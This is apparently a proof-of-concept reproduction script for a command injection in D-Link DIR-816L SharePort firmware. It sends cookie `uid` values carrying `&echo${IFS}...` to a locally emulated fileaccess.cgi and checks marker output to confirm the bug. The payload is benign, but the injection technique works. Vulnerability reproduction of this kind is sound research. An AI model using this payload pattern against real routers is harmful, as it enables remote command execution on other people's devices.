#!/usr/bin/env python3
"""CVE-2026-147590 -- D-Link DIR-816L SharePort GetDirectServer command injection.

Target: the firmware's own /htdocs/fileaccess.cgi (2.06b01) running on a real
big-endian MIPS Linux kernel inside the container.  REPORT.md explains why
qemu-user cannot run this handler at all and why the image is a full system.

THE SINK
--------
HandleGetDirectServer (entry 0x40f700, reached from the table at 0x43332c)
builds a shell command with sprintf at 0x40c7b0 and executes it with system()
at 0x40c7c8:

    xmldbc -P /etc/scripts/wfa_igd_handle.php -V MODE=DS_IPT -V C_IP=%s \\
           -V E_PORT=%d -V SSL=%d -V IGD_PORT=%d -V S_ID=%s &

Neither %s is sanitised.  They come from:

    C_IP  <- the `clientip` query parameter
    S_ID  <- the WebAccess session id, i.e. the `uid=` value in HTTP_COOKIE

WHICH ONE IS ACTUALLY INJECTABLE
--------------------------------
`clientip` is NOT.  The parameter parser validates it with inet_pton(AF_INET)
at 0x40b6c0 and returns errno 5001 for anything that is not a dotted quad --
confirmed live: `clientip=203.0.113.9;id` answers {"status":"fail","errno":5001}.

`S_ID` is.  The cookie value is forwarded to system() with & $ { } > | and
backticks intact.  Two properties of the target environment shape the payload:

  * the firmware's /bin/sh is BusyBox v1.14.1 ash, which does NOT implement
    $(command); the text is passed through literally.  Backticks DO work.
  * a literal space terminates the cookie value, so the payload spells its
    space as ${IFS}, which the shell expands after the split already happened.

EVIDENCE CHANNEL
----------------
system() runs `/bin/sh -c "<command>"` as a child of the CGI, so the injected
command inherits the CGI's stdout -- which is the HTTP response socket.  The
marker therefore arrives inside the response body of the very request that
caused it:

    {"status":"ok", "errno":5002, ...}[MARKSTART]CVE2026147590PWNED[MARKEND]

That is attributable by construction: a benign request's body does not contain
it, and the serial console (shared with the firmware's own daemons, which print
unrelated upnpc usage text there) is not involved in the verdict at all.

Every assertion is on those bytes, never on the HTTP status code.
"""
import argparse
import http.client
import sys
import time

MARK = "CVE2026147590PWNED"
MARK2 = "CVE2026147590BACKTICK"
BENIGN_UID = "A1abcdef"
BENIGN_IP = "203.0.113.9"

wrap = lambda m: "[MARKSTART]%s[MARKEND]" % m
# No literal space anywhere: a space ends the cookie value.  ${IFS} supplies the
# separator and `&` ends the firmware's own command so ours runs afterwards.
EXPLOIT_UID = "A1x&echo${IFS}%s" % wrap(MARK)
# Negative control for command substitution: this payload cannot be delivered,
# because a cookie value containing two backticks is dropped by the parser.
BACKTICK_UID = "A1y&echo${IFS}`echo${IFS}%s`" % wrap(MARK2)


def send(port, uid, clientip=BENIGN_IP, timeout=120):
    path = ("/dws/api/GetDirectServer"
            "?id=1&tok=t&ds_port=8080&ds_ssl=0&clientip=" + clientip)
    conn = http.client.HTTPConnection("127.0.0.1", port, timeout=timeout)
    conn.putrequest("GET", path)
    conn.putheader("Cookie", "uid=" + uid)
    conn.putheader("User-Agent", "cve-2026-147590-poc")
    conn.endheaders()
    resp = conn.getresponse()
    body = resp.read().decode("utf-8", "replace")
    conn.close()
    return resp.status, body


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-p", "--port", type=int, default=18080)
    ap.add_argument("--expect", choices=["vulnerable", "fixed"],
                    default="vulnerable")
    ap.add_argument("--retries", type=int, default=3)
    a = ap.parse_args()

    rows = []
    ok = True

    def check(kind, desc, observed, holds):
        nonlocal ok
        rows.append((kind, desc, observed, holds))
        if not holds:
            ok = False

    def attempt(uid, clientip=BENIGN_IP, needle=None):
        """The guest runs under TCG; retry before believing a negative."""
        needle = needle or MARK
        last = (0, "")
        for _ in range(a.retries):
            last = send(a.port, uid, clientip)
            if needle in last[1]:
                return last
            time.sleep(4)
        return last

    # ------------------------------------------------------------- control
    status, body = send(a.port, BENIGN_UID)
    check("control", "benign request reaches the handler",
          "HTTP %d, body %r" % (status, body.strip()[:46]), status == 200)
    check("control", "benign uid produces no injected output",
          "marker in body: %s" % (MARK in body), MARK not in body)

    # ------------------------------------------------ clientip is NOT the bug
    status, body = send(a.port, BENIGN_UID, clientip=BENIGN_IP + ";id")
    check("negative", "clientip rejected by inet_pton (0x40b6c0)",
          "HTTP %d, body %r" % (status, body.strip()[:46]),
          '"errno":5001' in body and MARK not in body)

    status, body = send(a.port, BENIGN_UID, clientip="1.2.3.4`id`")
    check("negative", "clientip rejects backticks too",
          "HTTP %d, body %r" % (status, body.strip()[:46]),
          '"errno":5001' in body)

    # ------------------------------------------------------------- exploit
    status, body = attempt(EXPLOIT_UID)
    check("exploit", "cookie uid -> system() -> new command runs",
          "marker %s in body: %s" % (MARK, MARK in body), MARK in body)
    check("exploit", "marker is the injected command's own output",
          "wrapped: %s" % (wrap(MARK) in body), wrap(MARK) in body)

    # ------------------------------------- command substitution does NOT work
    # The shell supports backticks but NOT $( ), and the cookie parser drops a
    # value containing two backticks (one passes, two gives 5003).  A
    # substitution-based payload therefore cannot be delivered at all.  Assert
    # this so the report's payload choice is backed by a check, not by prose.
    status, body = attempt(BACKTICK_UID, needle=MARK2)
    check("limit", "substitution payload is rejected before the sink",
          "HTTP %d, body %r" % (status, body.strip()[:46]),
          MARK2 not in body and '"errno":5003' in body)

    status, body = send(a.port, "A1abc`de`f")
    check("limit", "two backticks break cookie parsing (one is fine)",
          "HTTP %d, body %r" % (status, body.strip()[:46]),
          '"errno":5003' in body)

    # ------------------------------------------------------- normal flow intact
    status, body = send(a.port, BENIGN_UID)
    check("evidence", "handler still returns its own JSON",
          "%r" % (body.strip()[:46] if body.strip() else "<empty>"),
          '"errno":5002' in body)

    # -------------------------------------------------------------- report
    print("%-9s %-52s %-42s %s" % ("kind", "check", "observed", "holds?"))
    print("-" * 158)
    for kind, desc, observed, holds in rows:
        print("%-9s %-52s %-42s %s" % (kind, desc[:52], str(observed)[:42],
                                       "YES" if holds else "no"))
    print()

    if a.expect == "vulnerable":
        print("REPRO_VERDICT: PASS" if ok else "REPRO_VERDICT: FAIL")
    else:
        print("REPRO_VERDICT: PAPER-FIX-CONFIRMED" if not ok
              else "REPRO_VERDICT: FAIL")
    return 0 if ok == (a.expect == "vulnerable") else 1


if __name__ == "__main__":
    sys.exit(main())
